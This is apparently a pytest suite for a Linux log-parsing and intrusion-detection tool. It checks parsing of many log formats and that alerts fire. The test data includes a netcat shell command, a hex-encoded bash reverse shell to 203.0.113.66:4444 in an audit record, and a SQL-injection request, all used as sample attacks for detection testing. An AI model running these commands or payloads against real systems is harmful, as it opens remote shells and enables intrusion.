"""Every kind of log that Linux systems write, opened as a file and watched live."""

from __future__ import annotations

import bz2
import gzip
import json
import lzma
import shutil
import struct
import subprocess
from types import SimpleNamespace

import pytest

from sentinel.core.database import init_database
from sentinel.modules.detection import DetectionService, monitor
from sentinel.modules.logs.importer import LogImporter
from sentinel.modules.logs.preset import build_default_registry

BAD = "203.0.113.66"
ISO = "2026-01-15T09:01:{:02d}.123456+00:00 web1 "
OLD = "Jan 15 09:01:{:02d} web1 "
SSH = f"sshd[4242]: Failed password for root from {BAD} port 5555 ssh2"


def _utmp(user: str, host: str, seconds: int, kind: int = 6, arm: bool = False) -> bytes:
    layout, end = ("<h2xi32s4s32s256s2hq2q16s20s4x", b"") if arm else ("<h2xi32s4s32s256s2hi2i16s20s", b"")
    return struct.pack(layout, kind, 77, b"ssh:notty", b"ts/0", user.encode(), host.encode(), 0, 0, 0, seconds, 0, bytes(16), bytes(20)) + end


def _journal(second: int, message, **more) -> str:
    return json.dumps({
        "__REALTIME_TIMESTAMP": str((1768467660 + second) * 1_000_000), "__CURSOR": f"s={second}", "_HOSTNAME": "web1",
        "SYSLOG_IDENTIFIER": "sshd-session", "MESSAGE": message, "_CMDLINE": "nc -e /bin/sh 1.2.3.4", "_PID": "42", **more,
    })


@pytest.fixture
def scan(tmp_path):
    db = tmp_path / "s.db"
    init_database(db)

    def run(name: str, data):
        file = tmp_path / name
        file.write_bytes(data if isinstance(data, bytes) else data.encode())
        evidence = LogImporter(build_default_registry(), db).import_file(file)
        findings = DetectionService(db).scan_logs(evidence.id)
        first = DetectionService(db)
        with monitor.get_connection(first.db_path) as conn:
            rows = [dict(r) for r in conn.execute("SELECT * FROM events WHERE evidence_id = ? ORDER BY id", (evidence.id,))]
        return evidence, rows, {f.detection_rule for f in findings}

    return run


@pytest.mark.parametrize("name", ["auth.log", "secure", "auth.log.1"])
@pytest.mark.parametrize("stamp", [ISO, OLD])
def test_syslog_with_old_and_new_times(scan, name, stamp):
    evidence, rows, rules = scan(name, "\n".join(stamp.format(n) + SSH for n in range(12)) + "\nsecond line of a message\n")
    assert evidence.parser_name == "syslog" and evidence.record_count == 13  # the odd line is kept
    assert (rows[0]["hostname"], rows[0]["username"], rows[0]["source_ip"]) == ("web1", "root", BAD)
    assert rows[0]["timestamp"].endswith("-01-15T09:01:00+00:00") and "SEN-L001" in rules


@pytest.mark.parametrize("pack, end", [(gzip.compress, "gz"), (lzma.compress, "xz"), (bz2.compress, "bz2")])
def test_compressed_logs_are_read_like_the_original(scan, pack, end):
    evidence, _rows, rules = scan(f"auth.log.2.{end}", pack("\n".join(ISO.format(n) + SSH for n in range(12)).encode()))
    assert (evidence.parser_name, evidence.record_count) == ("syslog", 12) and "SEN-L001" in rules
    assert scan(f"x.json.{end}", pack(b'{"message": "a"}\n{"message": "b"}\n'))[0].parser_name == "json"
    assert scan(f"x.csv.{end}", pack(b"time,message\n2026-01-01 00:00:00,a\n"))[1][0]["message"] == "a"


def test_audit_log(scan):
    line = "type={} msg=audit(17684676{:02d}.123:{}): {}"
    lines = [line.format("USER_AUTH", n, n, f"pid=1 uid=0 auid=4294967295 msg='op=PAM:authentication acct=\"root\" "
                         f"exe=\"/usr/sbin/sshd\" hostname={BAD} addr={BAD} terminal=ssh res=failed'") for n in range(12)]
    lines.append(line.format("USER_LOGIN", 30, 30, f"pid=1 uid=0 msg='op=login acct=\"root\" exe=\"/usr/sbin/sshd\" addr={BAD} res=success'"))
    command = "bash -i >& /dev/tcp/203.0.113.66/4444 0>&1".encode().hex().upper()
    lines.append(line.format("EXECVE", 40, 40, f'argc=3 a0="bash" a1="-c" a2={command}'))
    evidence, rows, rules = scan("audit.log", "\n".join(lines))
    assert evidence.parser_name == "linux.audit" and rows[0]["timestamp"] == "2026-01-15T09:00:00+00:00"
    assert rows[-1]["message"].startswith("bash -c bash -i >& /dev/tcp") and rows[0]["username"] == "root"
    assert {"SEN-L001", "SEN-L003", "SEN-L007"} <= rules


@pytest.mark.parametrize("arm", [False, True])
def test_binary_login_records(scan, arm):
    evidence, rows, rules = scan("btmp", b"".join(_utmp("root", BAD, 1768467600 + n, arm=arm) for n in range(12)))
    assert (evidence.parser_name, evidence.record_count) == ("linux.logins", 12) and "SEN-L001" in rules
    assert rows[0]["timestamp"] == "2026-01-15T09:00:00+00:00" and rows[0]["username"] == "root"
    _evidence, rows, rules = scan("wtmp", _utmp("root", BAD, 1768467600, kind=7, arm=arm) + _utmp("", "", 1768467700, kind=8, arm=arm))
    assert rows[0]["message"].startswith("Accepted login for root") and "SEN-L015" in rules


def test_journal_export(scan):
    text = "\n".join([_journal(n, SSH.partition(": ")[2]) for n in range(12)] + [_journal(20, list(b"caf\xc3\xa9"))])
    evidence, rows, rules = scan("journal.json", text)
    assert evidence.record_count == 13 and rows[-1]["message"] == "café"
    assert (rows[0]["source"], rows[0]["hostname"], rows[0]["timestamp"]) == ("sshd-session", "web1", "2026-01-15T09:01:00+00:00")
    assert rules == {"SEN-L001"}  # the program's own command line is not an attack


def test_journal_file_without_the_fast_reader_needs_linux(scan, monkeypatch):
    monkeypatch.setenv("SENTINEL_PYTHON_READER", "1")
    monkeypatch.setattr(subprocess, "Popen", lambda *a, **k: (_ for _ in ()).throw(FileNotFoundError()))
    with pytest.raises(ValueError, match="journalctl --file"):
        scan("system.journal", b"LPKSHHRH" + bytes(200))


def test_logs_with_named_columns(scan):
    iis = ("#Software: Microsoft Internet Information Services 10.0\n#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query c-ip "
           f"cs(User-Agent) sc-status\n2026-01-15 09:00:00 10.0.0.20 GET /a.aspx id=1'+UNION+SELECT+1 {BAD} sqlmap/1.7 200\n")
    _evidence, rows, rules = scan("u_ex260115.log", iis)
    assert (rows[0]["source_ip"], rows[0]["destination_ip"]) == (BAD, "10.0.0.20") and {"SEN-L004", "SEN-L006"} <= rules
    zeek = f"#separator \\x09\n#fields\tts\tuid\tid.orig_h\tid.resp_h\tnote\n1768467600.5\tC1\t{BAD}\t10.0.0.20\tScan::Port_Scan\n"
    _evidence, rows, _rules = scan("notice.log", zeek)
    assert (rows[0]["timestamp"], rows[0]["source_ip"], rows[0]["event_type"]) == ("2026-01-15T09:00:00+00:00", BAD, "Scan::Port_Scan")


@pytest.mark.parametrize("line, when", [
    ("2026/01/15 09:00:00 [error] 7#7: *1 open() failed, client: 203.0.113.66", "2026-01-15T09:00:00+00:00"),
    ("[Thu Jan 15 09:00:00.123456 2026] [core:error] [pid 7] [client 203.0.113.66:5] AH0: x", "2026-01-15T09:00:00+00:00"),
    ("2026-01-15 09:00:00,123 fail2ban.actions [7]: NOTICE [sshd] Ban 203.0.113.66", "2026-01-15T09:00:00+00:00"),
    ('{"log": "from 203.0.113.66", "time": "2026-01-15T09:00:00.123456789Z", "remote_addr": "203.0.113.66"}', "2026-01-15T09:00:00+00:00"),
    ('{"ts": 1768467600.123, "client_ip": "203.0.113.66", "msg": "x"}', "2026-01-15T09:00:00+00:00"),
])
def test_other_programs(scan, line, when):
    _evidence, rows, _rules = scan("error_log", line + "\n")
    assert (rows[0]["timestamp"], rows[0]["source_ip"]) == (when, BAD)


def test_files_that_are_not_logs(scan):
    with pytest.raises(ValueError, match="cannot read this kind of file"):
        scan("lastlog", bytes(5000))
    assert scan("notes.txt", "sshd ok".encode("utf-16"))[1][0]["message"] == "sshd ok"


# --- Live ------------------------------------------------------------- #
def _watch(tmp_path, source) -> monitor.Watch:
    init_database(tmp_path / "s.db")
    return monitor.Watch(source, DetectionService(tmp_path / "s.db"))


@pytest.mark.parametrize("name, before, line, parser", [
    ("auth.log", "", ISO + SSH, "syslog"),  # empty when watching starts, as after a rotation
    ("secure", OLD.format(0) + "x: y\n", OLD + SSH, "syslog"),
    ("audit.log", "type=X msg=audit(1768467600.1:1): a=b\n",
     "type=USER_AUTH msg=audit(17684676{:02d}.1:2): msg='acct=\"root\" addr=" + BAD + " res=failed'", "linux.audit"),
    ("log.csv", "timestamp,message\n", "2026-01-15 09:00:{:02d},Failed password for root from " + BAD, "csv"),
    ("journal.json", "", '{{"timestamp": "2026-01-15T09:00:{:02d}Z", "message": "Failed password for root from ' + BAD + '"}}', "json"),
])
def test_text_logs_can_be_watched(tmp_path, name, before, line, parser):
    file = tmp_path / name
    file.write_text(before, encoding="utf-8")
    watch = _watch(tmp_path, monitor.open_source(str(file)))
    assert watch.poll().events == 0
    with file.open("a", encoding="utf-8") as f:
        f.writelines(line.format(n) + "\n" for n in range(12))
    result = watch.poll()
    assert result.events == 12 and "SEN-L001" in {a.detection_rule for a in result.alerts}
    assert watch.source.parser.name == parser


def test_login_records_can_be_watched(tmp_path):
    file = tmp_path / "btmp"
    file.write_bytes(_utmp("old", BAD, 1768467600))
    watch = _watch(tmp_path, monitor.open_source(str(file)))
    with file.open("ab") as f:
        f.write(b"".join(_utmp("root", BAD, 1768467600 + n) for n in range(12)) + b"cut off")
    result = watch.poll()
    assert result.events == 12 and result.alerts[0].detection_rule == "SEN-L001" and watch.poll().events == 0


def test_compressed_log_cannot_be_watched(tmp_path):
    (tmp_path / "a.log.gz").write_bytes(gzip.compress(b"x\n"))
    with pytest.raises(ValueError, match="cannot be watched"):
        monitor.open_source(str(tmp_path / "a.log.gz"))


def test_journal_can_be_watched(tmp_path, monkeypatch):
    calls = []

    def run(command, **_kwargs):
        calls.append(command[-1])
        lines = [_journal(1, "old")] if command[-1] == "--lines=1" else [_journal(n, SSH.partition(": ")[2]) for n in range(2, 14)]
        return SimpleNamespace(returncode=0, stdout="\n".join(lines).encode(), stderr=b"")

    monkeypatch.setattr(monitor.subprocess, "run", run)
    watch = _watch(tmp_path, monitor.open_source(monitor.JOURNAL))
    result = watch.poll()
    assert result.events == 12 and result.alerts[0].detection_rule == "SEN-L001"
    watch.poll()
    assert calls[1:] == ["--after-cursor=s=1", "--after-cursor=s=13"]
    monkeypatch.setattr(monitor.subprocess, "run", lambda *a, **k: SimpleNamespace(returncode=1, stdout=b"", stderr=b"Insufficient permissions"))
    with pytest.raises(PermissionError, match="usermod"):
        monitor.JournalTail()


def test_linux_without_log_files_uses_the_journal(monkeypatch):
    monkeypatch.setattr(monitor.sys, "platform", "linux")
    monkeypatch.setattr(monitor.shutil, "which", lambda name: "/usr/bin/" + name)
    monkeypatch.setattr(monitor.os, "access", lambda path, mode: path == "/var/log/syslog")
    assert monitor.default_sources() == [monitor.JOURNAL, "/var/log/syslog"]
    monkeypatch.setattr(monitor.os, "access", lambda path, mode: path == "/var/log/auth.log")
    assert monitor.default_sources() == ["/var/log/auth.log"]
    assert monitor.JOURNAL in monitor.available_sources()


@pytest.mark.skipif(not shutil.which("journalctl"), reason="needs systemd")
def test_real_journal(tmp_path):
    try:
        source = monitor.JournalTail()
    except OSError as exc:
        pytest.skip(str(exc))
    assert isinstance(source.read(), list)
